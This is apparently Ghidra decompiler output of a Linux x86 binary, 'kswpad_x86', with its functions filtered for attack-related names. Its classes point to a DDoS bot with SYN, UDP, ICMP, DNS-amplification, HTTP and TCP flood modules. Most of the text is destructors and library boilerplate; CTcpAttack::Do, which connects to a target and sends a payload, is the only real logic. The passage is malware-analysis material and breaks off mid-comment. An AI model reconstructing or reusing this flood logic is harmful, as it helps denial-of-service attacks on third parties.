/*
 * Decompilato con Ghidra 11.4.3
 * Programma: kswpad_x86
 * Architettura: x86:LE:32:default
 * Filtro funzioni: .*
 */

// Selezione automatica: 224 di 3908 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- Do @ 08049306 ----

/* CTcpAttack::Do(unsigned int) */

undefined4 __thiscall CTcpAttack::Do(CTcpAttack *this,uint param_1)

{
  ushort uVar1;
  in_addr_t iVar2;
  undefined4 uVar3;
  char *pcVar4;
  int iVar5;
  uint uVar6;
  void *pvVar7;
  undefined4 local_20;
  string local_18 [4];
  in_addr local_14;
  int local_10;
  allocator<char> local_9;
  
  (**(code **)(*(int *)this + 0x18))(this,param_1);
  iVar2 = inet_addr("127.0.0.1");
  if (iVar2 == *(in_addr_t *)(this + 0xa8)) {
    local_20 = 0;
  }
  else {
    uVar3 = CNetBase::CreateSocket(6);
    *(undefined4 *)(this + 0x40) = uVar3;
    if (*(int *)(this + 0x40) < 1) {
      local_20 = 0xffffffff;
    }
    else {
      local_14.s_addr = *(in_addr_t *)(this + 0xa8);
      std::allocator<char>::allocator();
      pcVar4 = inet_ntoa(local_14);
                    /* try { // try from 080493b8 to 080493bc has its CatchHandler @ 080493c2 */
      std::string::string(local_18,pcVar4,&local_9);
      std::allocator<char>::~allocator(&local_9);
      uVar1 = *(ushort *)(this + 0xac);
                    /* try { // try from 0804940b to 080494fe has its CatchHandler @ 0804951a */
      pcVar4 = (char *)std::string::c_str(local_18);
      iVar5 = CNetBase::Connect(&local_10,*(int *)(this + 0x40),pcVar4,uVar1,5000);
      if (iVar5 == 0) {
        uVar6 = std::vector<char,std::allocator<char>>::size();
        pvVar7 = (void *)std::vector<char,std::allocator<char>>::operator[]
                                   ((vector<char,std::allocator<char>> *)(this + 0x44),0);
        CNetBase::Send(&local_10,*(int *)(this + 0x40),pvVar7,uVar6,5000);
        uVar6 = std::vector<char,std::allocator<char>>::size();
        pvVar7 = (void *)std::vector<char,std::allocator<char>>::operator[]
                                   ((vector<char,std::allocator<char>> *)(this + 0x50),0);
        CNetBase::Recv(&local_10,*(int *)(this + 0x40),pvVar7,uVar6,5000);
      }
      CNetBase::Close(*(int *)(this + 0x40));
      *(undefined4 *)(this + 0x40) = 0;
      CThreadCondition::Wait((CThreadCondition *)(this + 0x5c),1000);
      local_20 = 0;
      std::string::~string(local_18);
    }
  }
  return local_20;
}

// ---- ~CAttackBase @ 0804abc2 ----
/* CAttackBase::~CAttackBase() */

void __thiscall CAttackBase::~CAttackBase(CAttackBase *this)

{
  *(undefined ***)this = &PTR__CAttackBase_080ff308;
  return;
}

// ---- ~CAttackBase @ 0804abec ----
/* CAttackBase::~CAttackBase() */

void __thiscall CAttackBase::~CAttackBase(CAttackBase *this)

{
  *(undefined ***)this = &PTR__CAttackBase_080ff308;
  return;
}

// ---- ~CAttackBase @ 0804ac16 ----

/* CAttackBase::~CAttackBase() */

void __thiscall CAttackBase::~CAttackBase(CAttackBase *this)

{
  *(undefined ***)this = &PTR__CAttackBase_080ff308;
  operator_delete(this);
  return;
}

// ---- _Destroy<CThreadHttpGet**,std::allocator<CThreadHttpGet*>> @ 0804b3b0 ----
/* void std::_Destroy<CThreadHttpGet**, std::allocator<CThreadHttpGet*> >(CThreadHttpGet**,
   CThreadHttpGet**, std::allocator<CThreadHttpGet*>) */

void std::_Destroy<CThreadHttpGet**,std::allocator<CThreadHttpGet*>>
               (int param_1,int param_2,CThreadHttpGet **param_3)

{
  for (; param_1 != param_2; param_1 = param_1 + 4) {
    __gnu_cxx::__mt_alloc_base<CThreadHttpGet*>::destroy(param_3);
  }
  return;
}

// ---- ~CAttackIe @ 0804c896 ----

/* CAttackIe::~CAttackIe() */

void __thiscall CAttackIe::~CAttackIe(CAttackIe *this)

{
  *(undefined ***)this = &PTR__CAttackIe_080ff2a8;
                    /* try { // try from 0804c8b1 to 0804c8b5 has its CatchHandler @ 0804c8bb */
  CThreadCondition::DestroyCondition((CThreadCondition *)(this + 0x40));
                    /* try { // try from 0804c8ec to 0804c8f0 has its CatchHandler @ 0804c8f6 */
  CThreadCondition::~CThreadCondition((CThreadCondition *)(this + 0x40));
                    /* try { // try from 0804c927 to 0804c92b has its CatchHandler @ 0804c931 */
  CSubTask::~CSubTask((CSubTask *)(this + 4));
  CAttackBase::~CAttackBase((CAttackBase *)this);
  operator_delete(this);
  return;
}

// ---- ~CAttackIe @ 0804c98a ----
/* CAttackIe::~CAttackIe() */

void __thiscall CAttackIe::~CAttackIe(CAttackIe *this)

{
  *(undefined ***)this = &PTR__CAttackIe_080ff2a8;
                    /* try { // try from 0804c9a5 to 0804c9a9 has its CatchHandler @ 0804c9af */
  CThreadCondition::DestroyCondition((CThreadCondition *)(this + 0x40));
                    /* try { // try from 0804c9e0 to 0804c9e4 has its CatchHandler @ 0804c9ea */
  CThreadCondition::~CThreadCondition((CThreadCondition *)(this + 0x40));
                    /* try { // try from 0804ca1b to 0804ca1f has its CatchHandler @ 0804ca25 */
  CSubTask::~CSubTask((CSubTask *)(this + 4));
  CAttackBase::~CAttackBase((CAttackBase *)this);
  return;
}

// ---- ~CAttackTns @ 0804cbd2 ----

/* CAttackTns::~CAttackTns() */

void __thiscall CAttackTns::~CAttackTns(CAttackTns *this)

{
  *(undefined ***)this = &PTR__CAttackTns_080ff268;
                    /* try { // try from 0804cbed to 0804cbf1 has its CatchHandler @ 0804cbf7 */
  CThreadCondition::DestroyCondition((CThreadCondition *)(this + 0x4c));
                    /* try { // try from 0804cc28 to 0804cc2c has its CatchHandler @ 0804cc32 */
  CThreadCondition::~CThreadCondition((CThreadCondition *)(this + 0x4c));
                    /* try { // try from 0804cc63 to 0804cc67 has its CatchHandler @ 0804cc6d */
  std::vector<CThreadTns*,std::allocator<CThreadTns*>>::~vector
            ((vector<CThreadTns*,std::allocator<CThreadTns*>> *)(this + 0x40));
                    /* try { // try from 0804cc9e to 0804cca2 has its CatchHandler @ 0804cca8 */
  CSubTask::~CSubTask((CSubTask *)(this + 4));
  CAttackBase::~CAttackBase((CAttackBase *)this);
  operator_delete(this);
  return;
}

// ---- ~CAttackTns @ 0804cd00 ----
/* CAttackTns::~CAttackTns() */

void __thiscall CAttackTns::~CAttackTns(CAttackTns *this)

{
  *(undefined ***)this = &PTR__CAttackTns_080ff268;
                    /* try { // try from 0804cd1b to 0804cd1f has its CatchHandler @ 0804cd25 */
  CThreadCondition::DestroyCondition((CThreadCondition *)(this + 0x4c));
                    /* try { // try from 0804cd56 to 0804cd5a has its CatchHandler @ 0804cd60 */
  CThreadCondition::~CThreadCondition((CThreadCondition *)(this + 0x4c));
                    /* try { // try from 0804cd91 to 0804cd95 has its CatchHandler @ 0804cd9b */
  std::vector<CThreadTns*,std::allocator<CThreadTns*>>::~vector
            ((vector<CThreadTns*,std::allocator<CThreadTns*>> *)(this + 0x40));
                    /* try { // try from 0804cdcc to 0804cdd0 has its CatchHandler @ 0804cdd6 */
  CSubTask::~CSubTask((CSubTask *)(this + 4));
  CAttackBase::~CAttackBase((CAttackBase *)this);
  return;
}

// ---- ~CAttackCc @ 0804cf82 ----

/* CAttackCc::~CAttackCc() */

void __thiscall CAttackCc::~CAttackCc(CAttackCc *this)

{
  *(undefined ***)this = &PTR__CAttackCc_080ff228;
                    /* try { // try from 0804cf9d to 0804cfa1 has its CatchHandler @ 0804cfa7 */
  CThreadCondition::DestroyCondition((CThreadCondition *)(this + 0x4c));
                    /* try { // try from 0804cfd8 to 0804cfdc has its CatchHandler @ 0804cfe2 */
  CThreadCondition::~CThreadCondition((CThreadCondition *)(this + 0x4c));
                    /* try { // try from 0804d013 to 0804d017 has its CatchHandler @ 0804d01d */
  std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>::~vector
            ((vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>> *)(this + 0x40));
                    /* try { // try from 0804d04e to 0804d052 has its CatchHandler @ 0804d058 */
  CSubTask::~CSubTask((CSubTask *)(this + 4));
  CAttackBase::~CAttackBase((CAttackBase *)this);
  operator_delete(this);
  return;
}

// ---- ~CAttackCc @ 0804d0b0 ----
/* CAttackCc::~CAttackCc() */

void __thiscall CAttackCc::~CAttackCc(CAttackCc *this)

{
  *(undefined ***)this = &PTR__CAttackCc_080ff228;
                    /* try { // try from 0804d0cb to 0804d0cf has its CatchHandler @ 0804d0d5 */
  CThreadCondition::DestroyCondition((CThreadCondition *)(this + 0x4c));
                    /* try { // try from 0804d106 to 0804d10a has its CatchHandler @ 0804d110 */
  CThreadCondition::~CThreadCondition((CThreadCondition *)(this + 0x4c));
                    /* try { // try from 0804d141 to 0804d145 has its CatchHandler @ 0804d14b */
  std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>::~vector
            ((vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>> *)(this + 0x40));
                    /* try { // try from 0804d17c to 0804d180 has its CatchHandler @ 0804d186 */
  CSubTask::~CSubTask((CSubTask *)(this + 4));
  CAttackBase::~CAttackBase((CAttackBase *)this);
  return;
}

// ---- ~CTcpAttack @ 0804d32a ----

/* CTcpAttack::~CTcpAttack() */

void __thiscall CTcpAttack::~CTcpAttack(CTcpAttack *this)

{
  *(undefined ***)this = &PTR__CTcpAttack_080ff1e8;
                    /* try { // try from 0804d345 to 0804d349 has its CatchHandler @ 0804d34f */
  CThreadCondition::DestroyCondition((CThreadCondition *)(this + 0x5c));
                    /* try { // try from 0804d380 to 0804d384 has its CatchHandler @ 0804d38a */
  CThreadCondition::~CThreadCondition((CThreadCondition *)(this + 0x5c));
                    /* try { // try from 0804d3bb to 0804d3bf has its CatchHandler @ 0804d3c5 */
  std::vector<char,std::allocator<char>>::~vector
            ((vector<char,std::allocator<char>> *)(this + 0x50));
                    /* try { // try from 0804d3f6 to 0804d3fa has its CatchHandler @ 0804d400 */
  std::vector<char,std::allocator<char>>::~vector
            ((vector<char,std::allocator<char>> *)(this + 0x44));
                    /* try { // try from 0804d431 to 0804d435 has its CatchHandler @ 0804d43b */
  CSubTask::~CSubTask((CSubTask *)(this + 4));
  CAttackBase::~CAttackBase((CAttackBase *)this);
  operator_delete(this);
  return;
}

// ---- ~CTcpAttack @ 0804d494 ----
/* CTcpAttack::~CTcpAttack() */

void __thiscall CTcpAttack::~CTcpAttack(CTcpAttack *this)

{
  *(undefined ***)this = &PTR__CTcpAttack_080ff1e8;
                    /* try { // try from 0804d4af to 0804d4b3 has its CatchHandler @ 0804d4b9 */
  CThreadCondition::DestroyCondition((CThreadCondition *)(this + 0x5c));
                    /* try { // try from 0804d4ea to 0804d4ee has its CatchHandler @ 0804d4f4 */
  CThreadCondition::~CThreadCondition((CThreadCondition *)(this + 0x5c));
                    /* try { // try from 0804d525 to 0804d529 has its CatchHandler @ 0804d52f */
  std::vector<char,std::allocator<char>>::~vector
            ((vector<char,std::allocator<char>> *)(this + 0x50));
                    /* try { // try from 0804d560 to 0804d564 has its CatchHandler @ 0804d56a */
  std::vector<char,std::allocator<char>>::~vector
            ((vector<char,std::allocator<char>> *)(this + 0x44));
                    /* try { // try from 0804d59b to 0804d59f has its CatchHandler @ 0804d5a5 */
  CSubTask::~CSubTask((CSubTask *)(this + 4));
  CAttackBase::~CAttackBase((CAttackBase *)this);
  return;
}

// ---- ~CPacketAttack @ 0804db42 ----
/* CPacketAttack::~CPacketAttack() */

void __thiscall CPacketAttack::~CPacketAttack(CPacketAttack *this)

{
  *(undefined ***)this = &PTR__CPacketAttack_080fefe8;
                    /* try { // try from 0804db5f to 0804db63 has its CatchHandler @ 0804db69 */
  std::vector<char,std::allocator<char>>::~vector
            ((vector<char,std::allocator<char>> *)(this + 0xa4));
                    /* try { // try from 0804db9a to 0804db9e has its CatchHandler @ 0804dba4 */
  CConfig::~CConfig((CConfig *)(this + 0x44));
                    /* try { // try from 0804dbd5 to 0804dbd9 has its CatchHandler @ 0804dbdf */
  CSubTask::~CSubTask((CSubTask *)(this + 8));
  CAttackBase::~CAttackBase((CAttackBase *)this);
  return;
}

// ---- ~CAttackCompress @ 0804dc38 ----

/* CAttackCompress::~CAttackCompress() */

void __thiscall CAttackCompress::~CAttackCompress(CAttackCompress *this)

{
  *(undefined ***)this = &PTR__CAttackCompress_080ff1a8;
                    /* try { // try from 0804dc55 to 0804dc59 has its CatchHandler @ 0804dc5f */
  std::vector<CCompressPacket,std::allocator<CCompressPacket>>::~vector
            ((vector<CCompressPacket,std::allocator<CCompressPacket>> *)(this + 0xd8));
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  operator_delete(this);
  return;
}

// ---- ~CAttackCompress @ 0804dcb8 ----
/* CAttackCompress::~CAttackCompress() */

void __thiscall CAttackCompress::~CAttackCompress(CAttackCompress *this)

{
  *(undefined ***)this = &PTR__CAttackCompress_080ff1a8;
                    /* try { // try from 0804dcd5 to 0804dcd9 has its CatchHandler @ 0804dcdf */
  std::vector<CCompressPacket,std::allocator<CCompressPacket>>::~vector
            ((vector<CCompressPacket,std::allocator<CCompressPacket>> *)(this + 0xd8));
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  return;
}

// ---- ~CAttackAmp @ 0804dd38 ----

/* CAttackAmp::~CAttackAmp() */

void __thiscall CAttackAmp::~CAttackAmp(CAttackAmp *this)

{
  CDnsDomain *this_00;
  
  *(undefined ***)this = &PTR__CAttackAmp_080ff128;
  if (*(int *)(this + 0xdc) != 0) {
    this_00 = *(CDnsDomain **)(this + 0xdc);
    if (this_00 != (CDnsDomain *)0x0) {
                    /* try { // try from 0804dd6e to 0804dd72 has its CatchHandler @ 0804dd93 */
      CDnsDomain::~CDnsDomain(this_00);
      operator_delete(this_00);
    }
    *(undefined4 *)(this + 0xdc) = 0;
  }
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  operator_delete(this);
  return;
}

// ---- ~CAttackAmp @ 0804ddec ----
/* CAttackAmp::~CAttackAmp() */

void __thiscall CAttackAmp::~CAttackAmp(CAttackAmp *this)

{
  CDnsDomain *this_00;
  
  *(undefined ***)this = &PTR__CAttackAmp_080ff128;
  if (*(int *)(this + 0xdc) != 0) {
    this_00 = *(CDnsDomain **)(this + 0xdc);
    if (this_00 != (CDnsDomain *)0x0) {
                    /* try { // try from 0804de22 to 0804de26 has its CatchHandler @ 0804de47 */
      CDnsDomain::~CDnsDomain(this_00);
      operator_delete(this_00);
    }
    *(undefined4 *)(this + 0xdc) = 0;
  }
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  return;
}

// ---- ~CAttackIcmp @ 0804dea0 ----

/* CAttackIcmp::~CAttackIcmp() */

void __thiscall CAttackIcmp::~CAttackIcmp(CAttackIcmp *this)

{
  *(undefined ***)this = &PTR__CAttackIcmp_080ff0a8;
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  operator_delete(this);
  return;
}

// ---- ~CAttackIcmp @ 0804ded8 ----
/* CAttackIcmp::~CAttackIcmp() */

void __thiscall CAttackIcmp::~CAttackIcmp(CAttackIcmp *this)

{
  *(undefined ***)this = &PTR__CAttackIcmp_080ff0a8;
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  return;
}

// ---- ~CAttackSyn @ 0804df10 ----

/* CAttackSyn::~CAttackSyn() */

void __thiscall CAttackSyn::~CAttackSyn(CAttackSyn *this)

{
  *(undefined ***)this = &PTR__CAttackSyn_080ff068;
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  operator_delete(this);
  return;
}

// ---- ~CAttackSyn @ 0804df48 ----
/* CAttackSyn::~CAttackSyn() */

void __thiscall CAttackSyn::~CAttackSyn(CAttackSyn *this)

{
  *(undefined ***)this = &PTR__CAttackSyn_080ff068;
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  return;
}

// ---- ~CAttackUdp @ 0804df80 ----

/* CAttackUdp::~CAttackUdp() */

void __thiscall CAttackUdp::~CAttackUdp(CAttackUdp *this)

{
  *(undefined ***)this = &PTR__CAttackUdp_080ff028;
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  operator_delete(this);
  return;
}

// ---- ~CAttackUdp @ 0804dfb8 ----
/* CAttackUdp::~CAttackUdp() */

void __thiscall CAttackUdp::~CAttackUdp(CAttackUdp *this)

{
  *(undefined ***)this = &PTR__CAttackUdp_080ff028;
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  return;
}

// ---- ~CPacketAttack @ 0804dff0 ----

/* CPacketAttack::~CPacketAttack() */

void __thiscall CPacketAttack::~CPacketAttack(CPacketAttack *this)

{
  *(undefined ***)this = &PTR__CPacketAttack_080fefe8;
                    /* try { // try from 0804e00d to 0804e011 has its CatchHandler @ 0804e017 */
  std::vector<char,std::allocator<char>>::~vector
            ((vector<char,std::allocator<char>> *)(this + 0xa4));
                    /* try { // try from 0804e048 to 0804e04c has its CatchHandler @ 0804e052 */
  CConfig::~CConfig((CConfig *)(this + 0x44));
                    /* try { // try from 0804e083 to 0804e087 has its CatchHandler @ 0804e08d */
  CSubTask::~CSubTask((CSubTask *)(this + 8));
  CAttackBase::~CAttackBase((CAttackBase *)this);
  operator_delete(this);
  return;
}

// ---- ~CPacketAttack @ 0804e0e6 ----
/* CPacketAttack::~CPacketAttack() */

void __thiscall CPacketAttack::~CPacketAttack(CPacketAttack *this)

{
  *(undefined ***)this = &PTR__CPacketAttack_080fefe8;
                    /* try { // try from 0804e103 to 0804e107 has its CatchHandler @ 0804e10d */
  std::vector<char,std::allocator<char>>::~vector
            ((vector<char,std::allocator<char>> *)(this + 0xa4));
                    /* try { // try from 0804e13e to 0804e142 has its CatchHandler @ 0804e148 */
  CConfig::~CConfig((CConfig *)(this + 0x44));
                    /* try { // try from 0804e179 to 0804e17d has its CatchHandler @ 0804e183 */
  CSubTask::~CSubTask((CSubTask *)(this + 8));
  CAttackBase::~CAttackBase((CAttackBase *)this);
  return;
}

// ---- ~CAttackPrx @ 0804e37c ----

/* CAttackPrx::~CAttackPrx() */

void __thiscall CAttackPrx::~CAttackPrx(CAttackPrx *this)

{
  *(undefined ***)this = &PTR__CAttackPrx_080ff168;
                    /* try { // try from 0804e399 to 0804e39d has its CatchHandler @ 0804e3a3 */
  std::vector<CDnsDomain,std::allocator<CDnsDomain>>::~vector
            ((vector<CDnsDomain,std::allocator<CDnsDomain>> *)(this + 0xe0));
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  operator_delete(this);
  return;
}

// ---- ~CAttackPrx @ 0804e3fc ----
/* CAttackPrx::~CAttackPrx() */

void __thiscall CAttackPrx::~CAttackPrx(CAttackPrx *this)

{
  *(undefined ***)this = &PTR__CAttackPrx_080ff168;
                    /* try { // try from 0804e419 to 0804e41d has its CatchHandler @ 0804e423 */
  std::vector<CDnsDomain,std::allocator<CDnsDomain>>::~vector
            ((vector<CDnsDomain,std::allocator<CDnsDomain>> *)(this + 0xe0));
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  return;
}

// ---- ~CAttackDns @ 0804e47c ----

/* CAttackDns::~CAttackDns() */

void __thiscall CAttackDns::~CAttackDns(CAttackDns *this)

{
  *(undefined ***)this = &PTR__CAttackDns_080ff0e8;
                    /* try { // try from 0804e499 to 0804e49d has its CatchHandler @ 0804e4a3 */
  std::vector<CDnsDomain,std::allocator<CDnsDomain>>::~vector
            ((vector<CDnsDomain,std::allocator<CDnsDomain>> *)(this + 0xe0));
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  operator_delete(this);
  return;
}

// ---- ~CAttackDns @ 0804e4fc ----
/* CAttackDns::~CAttackDns() */

void __thiscall CAttackDns::~CAttackDns(CAttackDns *this)

{
  *(undefined ***)this = &PTR__CAttackDns_080ff0e8;
                    /* try { // try from 0804e519 to 0804e51d has its CatchHandler @ 0804e523 */
  std::vector<CDnsDomain,std::allocator<CDnsDomain>>::~vector
            ((vector<CDnsDomain,std::allocator<CDnsDomain>> *)(this + 0xe0));
  CPacketAttack::~CPacketAttack((CPacketAttack *)this);
  return;
}

// ---- _Destroy<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,std::allocator<CThreadHttpGet*>> @ 0804e932 ----
/* void std::_Destroy<__gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >, std::allocator<CThreadHttpGet*>
   >(__gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >, __gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >,
   std::allocator<CThreadHttpGet*>) */

void std::
     _Destroy<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,std::allocator<CThreadHttpGet*>>
               (undefined4 param_1,undefined4 param_2,CThreadHttpGet **param_3)

{
  bool bVar1;
  
  while( true ) {
    bVar1 = __gnu_cxx::operator!=((__normal_iterator *)&param_1,(__normal_iterator *)&param_2);
    if (!bVar1) break;
    __gnu_cxx::
    __normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
    ::operator*((__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
                 *)&param_1);
    __gnu_cxx::__mt_alloc_base<CThreadHttpGet*>::destroy(param_3);
    __gnu_cxx::
    __normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
    ::operator++((__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
                  *)&param_1);
  }
  return;
}

// ---- copy_b<CThreadHttpGet*> @ 08050190 ----

/* CThreadHttpGet** std::__copy_backward<true,
   std::random_access_iterator_tag>::copy_b<CThreadHttpGet*>(CThreadHttpGet* const*, CThreadHttpGet*
   const*, CThreadHttpGet**) */

CThreadHttpGet **
std::__copy_backward<true,std::random_access_iterator_tag>::copy_b<CThreadHttpGet*>
          (CThreadHttpGet **param_1,CThreadHttpGet **param_2,CThreadHttpGet **param_3)

{
  int iVar1;
  
  iVar1 = (int)param_2 - (int)param_1 >> 2;
  memmove(param_3 + -iVar1,param_1,iVar1 * 4);
  return param_3 + -iVar1;
}

// ---- __copy_backward_aux<CThreadHttpGet**,CThreadHttpGet**> @ 080501de ----
/* CThreadHttpGet** std::__copy_backward_aux<CThreadHttpGet**, CThreadHttpGet**>(CThreadHttpGet**,
   CThreadHttpGet**, CThreadHttpGet**) */

CThreadHttpGet **
std::__copy_backward_aux<CThreadHttpGet**,CThreadHttpGet**>
          (CThreadHttpGet **param_1,CThreadHttpGet **param_2,CThreadHttpGet **param_3)

{
  CThreadHttpGet **ppCVar1;
  
  ppCVar1 = __copy_backward<true,std::random_access_iterator_tag>::copy_b<CThreadHttpGet*>
                      (param_1,param_2,param_3);
  return ppCVar1;
}

// ---- copy_b_n<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>> @ 080501fe ----

/* __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > > std::__copy_backward_normal<true,
   true>::copy_b_n<__gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >, __gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >
   >(__gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >, __gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >,
   __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >) */

__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>> *
std::__copy_backward_normal<true,true>::
copy_b_n<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>>
          (__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
           *param_1)

{
  CThreadHttpGet **ppCVar1;
  CThreadHttpGet **ppCVar2;
  undefined4 *puVar3;
  CThreadHttpGet **local_14;
  
  puVar3 = (undefined4 *)
           __gnu_cxx::
           __normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
           ::base((__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
                   *)&stack0x00000010);
  ppCVar1 = (CThreadHttpGet **)*puVar3;
  puVar3 = (undefined4 *)
           __gnu_cxx::
           __normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
           ::base((__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
                   *)&stack0x0000000c);
  ppCVar2 = (CThreadHttpGet **)*puVar3;
  puVar3 = (undefined4 *)
           __gnu_cxx::
           __normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
           ::base((__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
                   *)&stack0x00000008);
  local_14 = __copy_backward_aux<CThreadHttpGet**,CThreadHttpGet**>
                       ((CThreadHttpGet **)*puVar3,ppCVar2,ppCVar1);
  __gnu_cxx::
  __normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>::
  __normal_iterator(param_1,&local_14);
  return param_1;
}

// ---- copy_backward<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>> @ 0805026a ----

/* __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >
   std::copy_backward<__gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >, __gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >
   >(__gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >, __gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >,
   __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >) */

undefined4 *
std::
copy_backward<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>>
          (undefined4 *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 local_20 [4];
  undefined1 local_e;
  undefined1 local_d;
  
  local_e = 1;
  local_d = 1;
  __copy_backward_normal<true,true>::
  copy_b_n<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>>
            (local_20,param_2,param_3,param_4);
  *param_1 = local_20[0];
  return param_1;
}

// ---- copy<CThreadHttpGet*> @ 080502a6 ----

/* CThreadHttpGet** std::__copy<true,
   std::random_access_iterator_tag>::copy<CThreadHttpGet*>(CThreadHttpGet* const*, CThreadHttpGet*
   const*, CThreadHttpGet**) */

CThreadHttpGet **
std::__copy<true,std::random_access_iterator_tag>::copy<CThreadHttpGet*>
          (CThreadHttpGet **param_1,CThreadHttpGet **param_2,CThreadHttpGet **param_3)

{
  memmove(param_3,param_1,(int)param_2 - (int)param_1);
  return (CThreadHttpGet **)(((int)param_2 - (int)param_1) + (int)param_3);
}

// ---- __copy_aux<CThreadHttpGet**,CThreadHttpGet**> @ 080502dc ----
/* CThreadHttpGet** std::__copy_aux<CThreadHttpGet**, CThreadHttpGet**>(CThreadHttpGet**,
   CThreadHttpGet**, CThreadHttpGet**) */

CThreadHttpGet **
std::__copy_aux<CThreadHttpGet**,CThreadHttpGet**>
          (CThreadHttpGet **param_1,CThreadHttpGet **param_2,CThreadHttpGet **param_3)

{
  CThreadHttpGet **ppCVar1;
  
  ppCVar1 = __copy<true,std::random_access_iterator_tag>::copy<CThreadHttpGet*>
                      (param_1,param_2,param_3);
  return ppCVar1;
}

// ---- copy_n<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>> @ 080502fc ----

/* __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
